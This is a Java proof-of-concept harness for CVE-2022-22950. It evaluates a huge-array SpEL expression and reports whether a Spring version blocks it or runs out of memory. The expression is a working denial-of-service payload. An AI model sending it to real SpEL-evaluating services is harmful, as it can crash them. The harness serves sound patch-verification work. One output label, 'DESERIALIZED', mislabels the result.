package poc;

import java.lang.reflect.InvocationTargetException;
import java.lang.reflect.Method;

/**
 * CVE-2022-22950 PoC: Spring SpEL array-element DoS.
 *
 * Vulnerable spring-expression <=5.3.16: SpEL `new int[N]` with very large N
 * allocates the array without bounds, causing OOM/long-running.
 * Patched 5.3.17+: throws SpelEvaluationException with code MAX_ARRAY_ELEMENTS_THRESHOLD_EXCEEDED
 * for N >= 256*1024.
 */
public class SpelHarness {
    public static void main(String[] args) throws Exception {
        Class<?> parserCls = Class.forName("org.springframework.expression.spel.standard.SpelExpressionParser");
        Object parser = parserCls.getDeclaredConstructor().newInstance();
        Method parseExpr = parserCls.getMethod("parseExpression", String.class);

        // Allocate a huge int[]; vulnerable doesn't bound, patched rejects with threshold error
        Object expr = parseExpr.invoke(parser, "new int[" + (Integer.MAX_VALUE / 8) + "]");
        Class<?> exprCls = expr.getClass();
        Method getValue = exprCls.getMethod("getValue");
        try {
            Object result = getValue.invoke(expr);
            System.out.println("OUTCOME: DESERIALIZED");
            System.out.println("CLASS  : " + (result == null ? "null" : result.getClass().getName()));
            System.exit(2);
        } catch (InvocationTargetException ite) {
            Throwable c = ite.getCause();
            String msg = c == null ? "" : (c.getMessage() == null ? "" : c.getMessage());
            String fc = c == null ? "" : c.getClass().getName();
            String low = (msg + " " + fc).toLowerCase();
            boolean blocked =
                    low.contains("max_array_elements")
                 || low.contains("array elements")
                 || low.contains("array exceeded")
                 || low.contains("threshold")
                 || low.contains("too large");
            boolean exploitReached = low.contains("outofmemoryerror") || low.contains("negativearraysize");
            if (blocked) {
                System.out.println("OUTCOME: BLOCKED");
                System.out.println("CAUSE  : " + fc);
                System.out.println("MSG    : " + msg);
                System.exit(0);
            }
            if (exploitReached) {
                System.out.println("OUTCOME: EXPLOIT_REACHED");
                System.out.println("CAUSE  : " + fc);
                System.out.println("MSG    : " + msg);
                System.exit(1);
            }
            System.out.println("OUTCOME: EXPLOIT_REACHED (unclassified)");
            System.out.println("CAUSE  : " + fc);
            System.out.println("MSG    : " + msg);
            System.exit(1);
        }
    }
}
